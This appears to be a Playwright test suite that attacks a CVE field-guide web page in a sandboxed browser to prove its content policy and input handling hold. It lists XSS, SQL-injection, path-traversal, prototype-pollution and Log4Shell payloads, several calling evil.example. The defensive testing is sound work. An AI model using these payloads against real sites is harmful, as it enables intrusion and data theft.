// Opens the finished page in a real browser, attacks it, and then uses it as a visitor would.
//
//   npm install --no-save playwright && npx playwright install chromium   (once)
//   cd website && node --test
//
// The page is served from a made-up address. Any request it sends anywhere else is caught
// and counts as a failure. Nothing here reaches the internet.
import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import { createRequire } from 'node:module';
import { join } from 'node:path';
import { after, before, describe, test } from 'node:test';
import { OUTPUT, SOURCE } from '../build.mjs';
import { safeLink } from '../src/guard.js';

const HOME = 'https://guide.example/';
const html = readFileSync(OUTPUT, 'utf8');
const { cves, catalog } = JSON.parse(readFileSync(join(SOURCE, 'cves.json'), 'utf8'));

let chromium;
try {
  ({ chromium } = createRequire(import.meta.url)('playwright'));
} catch {
  // Reported below as a skipped test, with the reason.
}

// Every payload sets window.breached if it ever runs, or asks for a file from evil.example.
const PAYLOADS = [
  '<script>window.breached=1</script>',
  '<img src=x onerror=window.breached=1>',
  '<img src=https://evil.example/pixel>',
  '<svg onload=window.breached=1>',
  '<svg><script>window.breached=1</script></svg>',
  '<svg><animate onbegin=window.breached=1 attributeName=x dur=1s>',
  '<details open ontoggle=window.breached=1><summary>x</summary></details>',
  '<iframe srcdoc="<script>parent.breached=1</script>"></iframe>',
  '<iframe src="javascript:parent.breached=1"></iframe>',
  '<a href="javascript:window.breached=1" id=x>click</a>',
  '<input autofocus onfocus=window.breached=1>',
  '<video><source onerror=window.breached=1></video>',
  '<math><mtext></form><form><mglyph><style></math><img src onerror=window.breached=1>',
  '<option><style></option></select><img src=x onerror=window.breached=1></style>', // CVE-2020-11023
  '<noscript><p title="</noscript><img src=x onerror=window.breached=1>">',
  '"><img src=x onerror=window.breached=1>',
  "' onmouseover='window.breached=1",
  '</textarea><script>window.breached=1</script>',
  '</script><script>window.breached=1</script>',
  '--><script>window.breached=1</script><!--',
  '<base href="https://evil.example/">',
  '<link rel=stylesheet href=https://evil.example/x.css>',
  '<meta http-equiv=refresh content="0;url=https://evil.example/">',
  '<form action=https://evil.example/><button>x</button></form>',
  'javascript:window.breached=1',
  '${window.breached=1}',
  '{{constructor.constructor("window.breached=1")()}}',
  '${jndi:ldap://evil.example/a}', // CVE-2021-44228
  "'; DROP TABLE flaws; --", // CVE-2023-34362
  '../../../../etc/passwd', // CVE-2021-41773
  '__proto__',
  'constructor',
  '{"__proto__":{"breached":1},"constructor":{"prototype":{"breached":1}}}',
  '{"cve":"<img src=x onerror=window.breached=1>","done":["<b>"],"query":{"toString":"x"},"sort":"constructor"}',
  '\u202e\u2066gnp.exe\u2069',
];

// The page as it would be with no content policy at all, to prove that the attacks are real.
const defenseless = html.replace(/(Content-Security-Policy" content=")[^"]+/, "$1default-src * data: 'unsafe-inline' 'unsafe-eval'");

const MARKUP = 'script, img, iframe, object, embed, base, form, link, video, math, a[href^="javascript" i], meta[http-equiv="refresh" i]';

if (!chromium) test('everything in a real browser', { skip: 'Playwright is not installed. See the top of this file.' });

describe('the finished page', { skip: !chromium, concurrency: 6 }, () => {
  let browser;
  before(async () => { browser = await chromium.launch(); });
  after(() => browser?.close());

  // Opens the page and records everything it should never do.
  async function open({ body = html, headers = {}, hash = '', before: prepare, ...options } = {}) {
    const context = await browser.newContext({ viewport: { width: 1200, height: 800 }, reducedMotion: 'reduce', ...options });
    const page = await context.newPage();
    page.setDefaultTimeout(5000);
    const bad = [];
    page.on('pageerror', (error) => bad.push(`error: ${error.message}`));
    page.on('dialog', (dialog) => { bad.push(`dialog: ${dialog.message()}`); dialog.dismiss(); });
    page.on('popup', () => bad.push('popup'));
    page.on('download', () => bad.push('download'));
    await context.route('**/*', (route) => {
      const url = route.request().url();
      if (url.split('#')[0] === HOME) return route.fulfill({ contentType: 'text/html; charset=utf-8', headers, body });
      bad.push(`request: ${url}`);
      return route.abort();
    });
    if (prepare) await page.addInitScript(prepare.run, prepare.input);
    await page.goto(HOME + hash);
    return { page, bad, close: () => context.close() };
  }

  const finished = (page) => page.waitForFunction(() => document.getElementById('stopped').textContent !== 'Testing');
  const input = (page, id, text) =>
    page.evaluate(([name, value]) => {
      const box = document.getElementById(name);
      box.value = value;
      box.dispatchEvent(new Event('input', { bubbles: true }));
    }, [id, text]);

  // What the page looks like to an attacker who hopes something slipped in.
  const inspect = (page) =>
    page.evaluate((markup) => ({
      breached: window.breached ?? {}.breached ?? null,
      markup: document.querySelectorAll(markup).length,
      handlers: [...document.querySelectorAll('*')].filter((node) => node.getAttributeNames().some((name) => name.startsWith('on'))).length,
      links: [...document.querySelectorAll('a')].map((link) => link.getAttribute('href')),
    }), MARKUP);

  async function assertClean(page, bad, label) {
    const seen = await inspect(page);
    assert.equal(seen.breached, null, `${label}: code ran`);
    assert.equal(seen.markup, 1, `${label}: the page's own script is the only such element`);
    assert.equal(seen.handlers, 0, `${label}: no inline handlers`);
    for (const href of seen.links) assert.ok(href.startsWith('#') || safeLink(href) === href, `${label}: ${href}`);
    assert.deepEqual(bad, [], label);
  }

  test('loads alone, throws nothing and stops all ten attacks', async () => {
    const { page, bad, close } = await open();
    await finished(page);
    assert.equal(await page.textContent('#stopped'), '10 of 10 stopped');
    assert.equal(await page.locator('.verdict', { hasText: /^Stopped\./ }).count(), 10);
    await page.click('#again');
    await page.waitForFunction(() => !document.getElementById('again').disabled);
    assert.equal(await page.textContent('#stopped'), '10 of 10 stopped');
    await assertClean(page, bad, 'after the ten attacks');
    await close();
  });

  test('the page admits it when an attack works', async () => {
    // A policy that only reports blocks nothing, so it must not count as protection.
    const reportOnly = { 'content-security-policy-report-only': "default-src 'none'; script-src 'none'" };
    for (const headers of [{}, reportOnly]) {
      const { page, bad, close } = await open({ body: defenseless, headers });
      await finished(page);
      assert.equal(await page.textContent('#stopped'), '6 of 10 stopped');
      const failed = await page.evaluate(() => [...document.querySelectorAll('#attacks > li')].filter((row) => row.querySelector('.verdict').textContent.startsWith('Not confirmed')).map((row) => row.id));
      assert.deepEqual(failed, ['attack-raw-html', 'attack-run-text', 'attack-outside-script', 'attack-exfiltrate']);
      assert.ok(bad.some((line) => line.startsWith('request: https://image.example')), 'without the policy, the request really leaves');
      await close();
    }
  });

  test('the page does not list rules that the browser ignores', async () => {
    // Anything visible in front of the policy ends <head> early, and browsers obey the policy only there.
    const { page, close } = await open({ body: html.replace('<meta charset', () => 'x<meta charset') });
    await finished(page);
    assert.equal(await page.textContent('#stopped'), '6 of 10 stopped');
    assert.equal(await page.locator('#policy dt').count(), 0);
    assert.match(await page.textContent('#secured'), /None are active on this copy of the page/);
    assert.match(await page.textContent('#attack-run-text .code code'), /^script-src: not active$/);
    await close();
  });

  test('the header recommended in the README stops framing and downloads, and breaks nothing', async () => {
    const [, value] = readFileSync(join(SOURCE, '../README.md'), 'utf8').match(/^Content-Security-Policy: (.+)$/m);
    const recommended = { 'content-security-policy': value };

    // Injected HTML that saves a file on the visitor's device without a click.
    const body = html.replace('<main>', () => '<main><meta http-equiv="refresh" content="0;url=data:application/zip;base64,QQ==">');
    const attack = async (headers) => {
      const { page, bad, close } = await open({ body, headers });
      for (let i = 0; i < 20 && bad.length === 0; i++) await page.waitForTimeout(100);
      await close();
      return bad;
    };
    const [without, protectedPage] = await Promise.all([attack({}), attack(recommended)]);
    assert.deepEqual(without, ['download'], 'without the header, the attack works');
    assert.deepEqual(protectedPage, []);

    for (const headers of [{}, recommended]) {
      const { page, bad, close } = await open({ headers });
      await finished(page);
      assert.equal(await page.textContent('#stopped'), '10 of 10 stopped');
      await page.check('#do-update');
      await page.reload();
      assert.ok(await page.isChecked('#do-update'), 'ticks are still saved');
      await page.context().route('https://frame.example/', (route) => route.fulfill({ contentType: 'text/html', body: `<iframe src="${HOME}"></iframe>` }));
      await page.goto('https://frame.example/');
      assert.equal(await page.frameLocator('iframe').locator('h1').count(), headers === recommended ? 0 : 1, 'shown inside another site');
      assert.deepEqual(bad, []);
      await close();
    }
  });

  test('the page admits it when a defense in its own code is gone', async () => {
    const broken = [
      ['node.append(...children.flat());', "if (String(children[0]).startsWith('<img')) node.append(document.createElement('b')); node.append(...children.flat());"],
      ['  const clean = Object.create(null);', '  if (input?.constructor?.prototype?.admin) return { ...input };\n  const clean = Object.create(null);'],
      ['return /^CVE-', "if (text === 'constructor') return cves[0];\n    return /^CVE-"],
      ['HOSTS.has(url.hostname)', 'true'],
      ['const wanted = simple(', 'for (const end = performance.now() + (text.length > 80 ? 60 : 0); performance.now() < end;);\n    const wanted = simple('],
      ['if (!HIDDEN.test(piece))', 'if (true)'],
    ];
    let body = defenseless;
    for (const [from, to] of broken) {
      assert.equal(body.split(from).length, 2, from);
      body = body.replace(from, () => to);
    }
    const { page, close } = await open({ body });
    await finished(page);
    const claimed = await page.evaluate(() => [...document.querySelectorAll('#attacks > li')].filter((row) => row.querySelector('.verdict').textContent.startsWith('Stopped')).map((row) => row.id));
    assert.deepEqual(claimed, [], 'nothing was stopped, so nothing may be called stopped');
    assert.equal(await page.textContent('#stopped'), '0 of 10 stopped');
    await close();
  });

  test('every attack shows the defense that stopped it, and every rule is explained', async () => {
    const { page, close } = await open();
    const shown = await page.evaluate(() => Object.fromEntries([...document.querySelectorAll('#attacks > li')].map((row) => [row.id.slice(7), row.querySelector('.code code').textContent])));
    const wanted = {
      text: ['function el(', 'function fill('], 'raw-html': ["require-trusted-types-for 'script'", "trusted-types 'none'"], 'run-text': ["script-src 'self' 'sha256-"],
      'outside-script': ["script-src 'self' 'sha256-"], exfiltrate: ["connect-src 'none'", "img-src 'none'"], poison: ['function readSaved('],
      builtin: ['function makeLibrary('], 'bad-link': ['function safeLink('], freeze: ['function clip('], 'hidden-text': ['function reveal('],
    };
    assert.deepEqual(Object.keys(shown), Object.keys(wanted));
    for (const [id, parts] of Object.entries(wanted)) for (const part of parts) assert.ok(shown[id].includes(part), `${id}: ${part}`);
    const rules = await page.evaluate(() => [...document.querySelectorAll('#policy dt')].map((rule) => [rule.textContent, rule.nextElementSibling.textContent]));
    assert.equal(rules.map(([rule]) => rule).join('; '), html.match(/Content-Security-Policy" content="([^"]+)"/)[1]);
    for (const [rule, meaning] of rules) assert.ok(meaning.length > 10, rule);
    await close();
  });

  test('a browser without Trusted Types is still protected by the rest of the policy', async () => {
    const body = html.replace("; require-trusted-types-for 'script'; trusted-types 'none'", '');
    assert.notEqual(body, html);
    // The page explains a policy line that is now missing, so take the text from the full one.
    const { page, bad, close } = await open({ body });
    await finished(page);
    assert.equal(await page.textContent('#stopped'), '10 of 10 stopped');
    assert.match(await page.textContent('#attack-raw-html .verdict'), /kept its script from running/);
    assert.equal((await inspect(page)).breached, null);
    assert.deepEqual(bad, []);
    await close();
  });

  test('every payload typed into every box stays text', async () => {
    const { page, bad, close } = await open();
    await finished(page);
    for (const payload of PAYLOADS) {
      for (const box of ['query', 'vector', 'draft']) await input(page, box, payload);
      await assertClean(page, bad, payload);
      const shown = await page.evaluate(() => [...document.querySelector('.echo').childNodes].filter((node) => node.nodeType === 3).map((node) => node.data).join(''));
      assert.equal(shown, payload.replace(/[\u202e\u2066\u2069]/g, ''), 'shown exactly as typed');
    }
    await close();
  });

  test('payloads in the address bar do nothing', async () => {
    const { page, bad, close } = await open();
    await finished(page);
    const openRows = () => page.evaluate(() => [...document.querySelectorAll('.flaw[open]')].map((row) => row.id));
    const atStart = await openRows();
    for (const payload of PAYLOADS) {
      await page.evaluate((text) => { location.hash = text; }, payload);
      await assertClean(page, bad, payload);
    }
    assert.deepEqual(await openRows(), atStart);
    await page.evaluate(() => { location.hash = 'cve-2014-0160'; });
    await page.waitForFunction(() => document.getElementById('cve-2014-0160').open);
    await close();
  });

  test('payloads in saved data are dropped (CVE-2019-10744)', async () => {
    const saved = [
      ...PAYLOADS,
      'null', '5', '"text"', '[]', '{"done":"do-update"}', '{"done":[null,5,{},["do-update"]]}',
      `{"done":${JSON.stringify(Array(200000).fill('do-update'))}}`,
    ];
    const { page, bad, close } = await open();
    for (const text of saved) {
      await page.evaluate((value) => localStorage.setItem('cve-field-guide', value), text);
      await page.reload();
      await finished(page);
      await assertClean(page, bad, text.slice(0, 80));
      assert.equal(await page.locator('#query').inputValue(), '', 'only the checklist is read back');
    }
    await page.evaluate(() => localStorage.setItem('cve-field-guide', '{"done":["do-update","constructor","<b>","do-update"],"query":"x"}'));
    await page.reload();
    assert.deepEqual(await page.evaluate(() => [...document.querySelectorAll('#protect :checked')].map((box) => box.id)), ['do-update']);
    assert.match(await page.textContent('#progress'), /^1 of 23 done/);
    await close();
  });

  test('a link that was cut short is not called safe', async () => {
    const { page, bad, close } = await open();
    const answer = async (text) => {
      await input(page, 'draft', text);
      return page.locator('#tried dd').nth(1).textContent();
    };
    assert.match(await answer('https://www.cve.org/CVERecord?id=CVE-2021-44228'), /^Allowed/);
    assert.match(await answer('https://evil.example/'), /^Refused/);
    assert.match(await answer(`https://www.cve.org${'\ufe00'.repeat(381)}.evil.example/login`), /^Not checked/);
    assert.deepEqual(bad, []);
    await close();
  });

  test('going back or using a second tab loses no tick and shows no old choice', async () => {
    const { page, bad, close } = await open();
    const ticked = () => page.evaluate(() => [...document.querySelectorAll('#protect :checked')].map((box) => box.id));
    await page.selectOption('#show', 'ransomware');
    await page.check('#do-update');
    const second = await page.context().newPage();
    await second.goto(HOME);
    await page.check('#do-manager');
    await second.check('#do-long');
    await second.uncheck('#do-update');
    await page.goto('about:blank');
    await page.goBack();
    await finished(page);
    assert.deepEqual(await ticked(), ['do-manager', 'do-long']);
    assert.equal(await page.locator('#show').inputValue(), 'all');
    assert.equal(await page.locator('.flaw').count(), 33);
    assert.deepEqual(bad, []);
    await close();
  });

  test('payloads handed over by a previous version of the page are checked too', async () => {
    const run = (saved) => {
      window.claude = { hot: { snapshot: (get) => { window.takeSnapshot = get; }, ready: (use) => use(JSON.parse(saved)) } };
    };
    const hostile = JSON.stringify({
      cve: 'constructor', vector: 'CVSS:3.1/AV:X', query: '<img src=x onerror=window.breached=1>', show: '__proto__', sort: 'toString',
      draft: { toString: 'x' }, done: ['do-long', '<script>'], extra: 1,
    });
    const { page, bad, close } = await open({ before: { run, input: hostile } });
    await finished(page);
    await assertClean(page, bad, 'hostile state');
    const kept = await page.evaluate(() => window.takeSnapshot());
    assert.equal(kept.cve, 'CVE-2021-44228');
    assert.equal(kept.show, 'all');
    assert.equal(kept.sort, 'new');
    assert.deepEqual(kept.done, ['do-long']);
    assert.equal('extra' in kept, false);
    await close();

    // The first flaw in the list was scored with CVSS 4.0, so it is not on the scale.
    const long = JSON.stringify({ cve: cves[0].id, draft: 'a'.repeat(9999), query: 'a'.repeat(9999) });
    const cut = await open({ before: { run, input: long } });
    const { cve, draft, query } = await cut.page.evaluate(() => window.takeSnapshot());
    assert.deepEqual([cve, draft.length, query.length], ['CVE-2021-44228', 400, 80]);
    assert.deepEqual(cut.bad, []);
    await cut.close();

    const good = JSON.stringify({ ...kept, cve: 'CVE-2014-0160', vector: 'CVSS:3.1/AV:P/AC:H/PR:H/UI:R/S:U/C:L/I:N/A:N', query: 'memory', sort: 'score' });
    const second = await open({ before: { run, input: good } });
    assert.equal(await second.page.locator('#pick').inputValue(), 'CVE-2014-0160');
    assert.equal(await second.page.textContent('#score'), '1.6');
    assert.equal(await second.page.locator('#query').inputValue(), 'memory');
    await second.close();
  });

  test('HTML slipped into the page before it reaches you cannot run or load anything', async () => {
    // Meta refresh is left out on purpose: no content policy can stop it. The page says so.
    const injected = PAYLOADS.filter((payload) => payload.startsWith('<') && !payload.includes('refresh')).join('\n');
    const loads = '<script src="https://evil.example/x.js"></script><script type=module>window.breached=1</script><object data="https://evil.example/x"></object><embed src="https://evil.example/x"><style>@import "https://evil.example/x.css"; body { background: url(https://evil.example/x) }</style><p style="background:url(https://evil.example/x)">x</p>';
    const inject = (body, spot) => body.replace(spot, () => `${loads}${injected}</math></svg></noscript></select></style>${spot}`);

    const control = await open({ body: inject(defenseless, '<main>') });
    await control.page.waitForFunction(() => window.breached);
    assert.ok(control.bad.some((line) => line.includes('evil.example')), 'without the policy, the same HTML runs and loads files');
    await control.close();

    for (const spot of ['<main>', '</main>']) {
      const { page, bad, close } = await open({ body: inject(html, spot) });
      await page.waitForTimeout(300);
      assert.equal(await page.evaluate(() => window.breached ?? null), null);
      assert.equal(await page.evaluate(() => document.baseURI), HOME, 'an injected base tag is ignored');
      assert.deepEqual(bad.filter((line) => line.startsWith('request') || line.startsWith('dialog')), []);
      await close();
    }
  });

  test('a script or style with one changed character does not run', async () => {
    const script = await open({ body: html.replace("'use strict';", "'use strict' ;") });
    await script.page.waitForTimeout(300);
    assert.equal(await script.page.textContent('#stopped'), 'Testing');
    assert.equal(await script.page.locator('#flaws *').count(), 0);
    await script.close();
    const style = await open({ body: html.replace('--hot: #ff4f00', '--hot: #ff4f01') });
    assert.equal(await style.page.evaluate(() => getComputedStyle(document.body).marginTop), '8px', 'browser default, so no styles applied');
    await style.close();
  });

  test('five million characters in each box do not freeze the page (CVE-2022-25883)', async () => {
    const { page, bad, close } = await open();
    await finished(page);
    const slowest = await page.evaluate(() => {
      const huge = '<'.repeat(5_000_000);
      return Math.max(...['query', 'vector', 'draft'].map((id) => {
        const box = document.getElementById(id);
        box.value = huge;
        const start = performance.now();
        box.dispatchEvent(new Event('input', { bubbles: true }));
        return performance.now() - start;
      }));
    });
    assert.ok(slowest < 500, `${Math.round(slowest)} ms`);
    assert.equal(await page.locator('#query').inputValue().then((text) => text.length), 80);
    assert.equal(await page.locator('#draft').inputValue().then((text) => text.length), 400);
    assert.deepEqual(bad, []);
    await close();
  });

  // --- Everyday use ---------------------------------------------------------------

  test('the scale, the search and the checklist work', async () => {
    const { page, bad, close } = await open();
    await page.selectOption('#pick', 'CVE-2014-0160');
    assert.equal(await page.textContent('#score'), '7.5');
    await page.click('#higher');
    assert.notEqual(await page.textContent('#flawId'), 'CVE-2014-0160');
    await page.selectOption('#pick', 'CVE-2021-44228');
    await page.check('input[name=C][value=N]');
    await page.check('input[name=I][value=N]');
    await page.check('input[name=A][value=N]');
    assert.equal(await page.textContent('#score'), '0.0');
    assert.match(await page.textContent('#flawText'), /real flaw scores 10\.0/);
    await page.click('#reset');
    assert.equal(await page.textContent('#score'), '10.0');
    await page.fill('#vector', 'CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N');
    assert.equal(await page.textContent('#score'), '6.1');
    await page.fill('#vector', 'nonsense');
    assert.match(await page.textContent('#vectorNote'), /Not a complete/);

    await page.fill('#query', 'ransomware nobody would write this');
    assert.ok(await page.locator('#none').isVisible());
    await page.click('#clear');
    await page.selectOption('#show', 'ransomware');
    assert.equal(await page.textContent('#found'), `${await page.locator('.flaw').count()} flaws`);
    await page.selectOption('#sort', 'score');
    assert.equal(await page.locator('.flaw .points').first().textContent(), '10.0');
    await page.goto(`${HOME}#cve-2024-3094`);
    await page.waitForFunction(() => document.getElementById('cve-2024-3094')?.open);

    await page.check('#do-backup');
    assert.match(await page.textContent('#progress'), /^1 of 23 done/);
    await page.reload();
    assert.ok(await page.isChecked('#do-backup'));
    assert.deepEqual(bad, []);
    await close();
  });

  test('the scale: every block, both arrows and the pointer', async () => {
    const { page, bad, close } = await open();
    const count = cves.filter((cve) => cve.version.startsWith('3')).length;
    const blocks = await page.evaluate(() => [...document.querySelectorAll('#ruler .block')].map((block) => {
      const box = block.getBoundingClientRect();
      return { name: block.textContent.replace(/, [\d.]+$/, ''), x: box.x + box.width / 2, y: box.y + box.height / 2 };
    }));
    assert.equal(blocks.length, count);
    const now = () => page.evaluate(() => {
      const middle = (node) => { const box = node.getBoundingClientRect(); return box.x + box.width / 2; };
      const numbers = [...document.querySelectorAll('#ruler .number')].map(middle);
      const pointer = ((middle(document.querySelector('#ruler .slider line')) - numbers[0]) / (numbers[10] - numbers[0])) * 10;
      const score = Number(document.getElementById('score').textContent);
      return { name: document.getElementById('pick').selectedOptions[0].textContent, score, apart: Math.abs(pointer - score) };
    });
    for (const { name, x, y } of blocks) {
      await page.mouse.click(x, y);
      const seen = await now();
      assert.equal(seen.name, name);
      assert.ok(seen.apart < 0.06, `the pointer stands at the score of ${name}`);
    }
    for (const key of ['C', 'I', 'A']) await page.check(`input[name=${key}][value=N]`);
    assert.deepEqual((await now()).score, 0);
    assert.ok((await now()).apart < 0.06, 'the pointer follows the answers');

    const walk = (id) => page.evaluate(([button, times]) => Array.from({ length: times }, () => {
      document.getElementById(button).click();
      return document.getElementById('flawId').textContent;
    }), [id, count]);
    const right = await walk('higher');
    assert.equal(new Set(right).size, count, 'the right arrow visits every flaw and starts over');
    assert.deepEqual(await walk('lower'), [...right.slice(0, -1).reverse(), right.at(-1)], 'the left arrow goes back the same way');
    assert.deepEqual(bad, []);
    await close();
  });

  test('a tap on the scale while its blocks are out of sight changes nothing', async () => {
    const { page, close } = await open({ viewport: { width: 390, height: 844 }, hasTouch: true, isMobile: true });
    await page.check('input[name=A][value=L]');
    const before = await page.locator('#vector').inputValue();
    await page.evaluate(() => document.getElementById('reading').scrollIntoView({ block: 'center' }));
    const y = await page.evaluate(() => document.getElementById('ruler').getBoundingClientRect().bottom - 30);
    assert.ok(y > 0 && y < 100, 'the scale sticks to the top');
    await page.touchscreen.tap(120, y);
    await page.waitForTimeout(100);
    assert.equal(await page.locator('#vector').inputValue(), before);
    await close();
  });

  test('an incomplete vector can be copied as it is, or undone', async () => {
    const { page, close } = await open({ permissions: ['clipboard-read', 'clipboard-write'] });
    const start = await page.locator('#vector').inputValue();
    await page.click('#copyVector');
    assert.equal(await page.evaluate(() => navigator.clipboard.readText()), start);
    await page.fill('#vector', 'CVSS:3.1/AV:N');
    await page.click('#copyVector');
    assert.equal(await page.evaluate(() => navigator.clipboard.readText()), 'CVSS:3.1/AV:N');
    await page.click('#reset');
    assert.equal(await page.locator('#vector').inputValue(), start);
    assert.equal(await page.textContent('#vectorNote'), '');
    await close();
  });

  test('the filters, the order, the links and the dots match the data', async () => {
    const { page, close } = await open();
    const shown = () => page.evaluate(() => [...document.querySelectorAll('.flaw')].map((row) => row.id.toUpperCase()));
    const kinds = { all: () => true, exploited: (cve) => cve.exploited, ransomware: (cve) => cve.ransomware, page: (cve) => cve.attack };
    for (const [value, keep] of Object.entries(kinds)) {
      await page.selectOption('#show', value);
      assert.deepEqual((await shown()).sort(), cves.filter(keep).map((cve) => cve.id).sort(), value);
    }
    await page.selectOption('#show', 'all');
    const orders = { new: (a, b) => b.date.localeCompare(a.date), old: (a, b) => a.date.localeCompare(b.date), score: (a, b) => b.score - a.score };
    for (const [value, order] of Object.entries(orders)) {
      await page.selectOption('#sort', value);
      const list = (await shown()).map((id) => cves.find((cve) => cve.id === id));
      assert.ok(list.every((cve, i) => i === 0 || order(list[i - 1], cve) <= 0), value);
    }
    const wrong = await page.evaluate(() => [...document.querySelectorAll('.flaw')].filter((row) => [...row.querySelectorAll('.links a[href^="https"]')].filter((link) => link.href.endsWith(row.id.toUpperCase())).length !== 2).map((row) => row.id));
    assert.deepEqual(wrong, [], 'both outside links carry the number of their own flaw');
    assert.equal(await page.locator('#dots i').count(), Math.round(catalog.records / catalog.listed));
    assert.equal(await page.locator('#dots .on').count(), 1);
    await close();
  });

  test('links to a flaw open it every time and take the keyboard along', async () => {
    const direct = await open({ hash: '#cve-2014-0160' });
    assert.ok(await direct.page.evaluate(() => document.getElementById('cve-2014-0160').open), 'a link from another site');
    await direct.page.waitForTimeout(200); // the page draws itself once more after it has loaded
    await direct.page.keyboard.press('Tab');
    assert.equal(await direct.page.evaluate(() => document.activeElement.closest('.flaw')?.id), 'cve-2014-0160', 'the keyboard starts there');
    await direct.close();

    const { page, bad, close } = await open();
    const focused = () => page.evaluate(() => document.activeElement.closest('.flaw')?.id ?? document.activeElement.id);
    const link = page.locator('#attack-run-text .tried a');
    await link.click();
    await page.waitForFunction(() => document.activeElement.closest('#cve-2021-44228'));
    await page.fill('#query', 'heartbleed');
    await link.click();
    await page.waitForFunction(() => document.activeElement.closest('#cve-2021-44228'));
    assert.ok(await page.locator('#cve-2021-44228').isVisible(), 'the same link again, although the search had hidden the flaw');
    await page.evaluate(() => { document.getElementById('cve-2014-0160').open = true; });
    await page.click('#cve-2014-0160 .quiet');
    assert.equal(await page.textContent('#flawId'), 'CVE-2014-0160');
    assert.equal(await focused(), 'pick', 'after "Show on the scale"');
    assert.deepEqual(bad, []);
    await close();
  });

  test('the keyboard focus is never hidden behind the header or the scale', async () => {
    const { page, close } = await open({ viewport: { width: 1366, height: 650 } });
    await page.evaluate(() => scrollTo(0, document.body.scrollHeight));
    await page.locator('footer a').last().focus();
    const hidden = [];
    let steps = 0;
    for (; steps < 200; steps++) {
      await page.keyboard.press('Shift+Tab');
      const at = await page.evaluate(() => {
        const node = document.activeElement;
        if (node === document.body) return null;
        const face = node.matches('.choices input') ? node.nextElementSibling : node;
        const box = face.getBoundingClientRect();
        const top = document.elementFromPoint(box.x + box.width / 2, box.y + box.height / 2);
        return { name: node.id || node.textContent.slice(0, 30) || `${node.name}:${node.value}`, covered: !top || (!!top.closest('.top, #ruler') && !top.contains(face)) };
      });
      if (!at) break;
      if (at.covered) hidden.push(at.name);
    }
    assert.ok(steps > 100, `${steps} stops`);
    assert.deepEqual(hidden, []);
    await close();
  });

  test('works when storage is blocked, and in browsers from before 2024', async () => {
    const blocked = await open({ before: { run: () => Object.defineProperty(window, 'localStorage', { get() { throw new DOMException('blocked', 'SecurityError'); } }) } });
    await blocked.page.check('#do-update');
    assert.match(await blocked.page.textContent('#progress'), /^1 of 23 done/);
    assert.deepEqual(blocked.bad, []);
    await blocked.close();

    // Removes what arrived in 2023 and 2024. The changed style no longer has its fingerprint, so it is let in by hand.
    const body = html.replaceAll('light-dark(', 'not-known-yet(').replace(/style-src '[^']+'/, "style-src 'unsafe-inline'");
    const run = () => { for (const name of ['toReversed', 'toSorted', 'toSpliced', 'with', 'findLast', 'findLastIndex']) delete Array.prototype[name]; };
    const { page, bad, close } = await open({ body, before: { run }, colorScheme: 'dark' });
    await finished(page);
    assert.equal(await page.textContent('#stopped'), '10 of 10 stopped');
    assert.equal(await page.locator('.flaw').count(), cves.length);
    const look = await page.evaluate(() => {
      const css = (selector, name) => getComputedStyle(document.querySelector(selector))[name];
      return [css('body', 'backgroundColor'), css('body', 'color'), css('#do-update', 'borderTopStyle'), css('#ruler .steel', 'fill'), css('#dots i', 'backgroundColor')];
    });
    assert.deepEqual(look, ['rgb(233, 234, 236)', 'rgb(14, 15, 17)', 'solid', 'rgb(211, 213, 217)', 'rgb(164, 168, 175)'], 'the light colors');
    assert.deepEqual(bad, []);
    await close();
  });

  test('can be seen, zoomed, heard and printed', async () => {
    for (const colorScheme of ['light', 'dark']) {
      const { page, close } = await open({ colorScheme });
      await page.keyboard.press('Tab');
      assert.equal(await page.evaluate(() => getComputedStyle(document.activeElement).outlineStyle), 'solid', 'the focused control has a ring');
      const colors = await page.evaluate(() => {
        const css = (selector, name) => getComputedStyle(document.querySelector(selector))[name];
        return { chosen: css('.choices input:checked + span', 'backgroundColor'), other: css('.choices input:not(:checked) + span', 'backgroundColor'), text: css('.caption', 'color'), ground: css('body', 'backgroundColor') };
      });
      assert.notEqual(colors.chosen, colors.other, 'the chosen answer looks different');
      const light = (color) => color.match(/\d+/g).slice(0, 3).map((v) => v / 255).map((v) => (v <= 0.04045 ? v / 12.92 : ((v + 0.055) / 1.055) ** 2.4)).reduce((sum, v, i) => sum + v * [0.2126, 0.7152, 0.0722][i], 0);
      const [high, low] = [light(colors.text), light(colors.ground)].sort((a, b) => b - a);
      assert.ok((high + 0.05) / (low + 0.05) >= 4.5, `small text has enough contrast, ${colorScheme}`);
      assert.deepEqual(await page.evaluate(() => [...document.fonts].map((font) => font.status)), ['loaded']);
      for (const id of ['reading', 'found', 'stopped', 'progress', 'vectorNote']) assert.equal(await page.locator(`#${id}[aria-live], #${id}[role=status]`).count(), 1, `${id} is announced`);
      assert.doesNotMatch(await page.getAttribute('meta[name=viewport]', 'content'), /user-scalable|maximum-scale/);
      await page.emulateMedia({ media: 'print' });
      assert.ok(await page.locator('#ruler').isHidden(), 'the scale is drawn for the screen and would be cut off on paper');
      const faint = await page.evaluate(() => ['#do-update', '.choices span', '.bar', '#dots i'].filter((selector) => getComputedStyle(document.querySelector(selector)).printColorAdjust !== 'exact'));
      assert.deepEqual(faint, [], 'ticks, answers, bars and dots are printed');
      await close();
    }
  });

  test('fits a phone, a tablet and a desktop in both themes', async () => {
    for (const colorScheme of ['light', 'dark']) {
      for (const width of [320, 360, 720, 1200, 1600]) {
        const { page, close } = await open({ viewport: { width, height: 800 }, colorScheme });
        await page.evaluate(() => document.querySelectorAll('details').forEach((row) => { row.open = true; }));
        const over = await page.evaluate(() => document.documentElement.scrollWidth - document.documentElement.clientWidth);
        assert.ok(over <= 0, `${over}px too wide at ${width}px, ${colorScheme}`);
        await close();
      }
    }
  });

  test('every control has a name, and the advice works without JavaScript', async () => {
    const { page, close } = await open();
    await finished(page);
    const nameless = await page.evaluate(() =>
      [...document.querySelectorAll('button, input, select, textarea, a')]
        .filter((node) => !(node.labels?.[0] ?? node).textContent.trim() && !node.getAttribute('aria-label'))
        .map((node) => node.outerHTML.slice(0, 100)));
    assert.deepEqual(nameless, []);
    const missing = await page.evaluate(() => [...document.querySelectorAll('a[href^="#"]')].map((a) => a.getAttribute('href').slice(1)).filter((id) => !document.getElementById(id)));
    assert.deepEqual(missing, [], 'every link on the page has a target');
    await close();
    const plain = await open({ javaScriptEnabled: false });
    assert.ok(await plain.page.locator('#hacked li').first().isVisible());
    assert.ok(await plain.page.locator('noscript p').isVisible());
    await plain.close();
  });
});
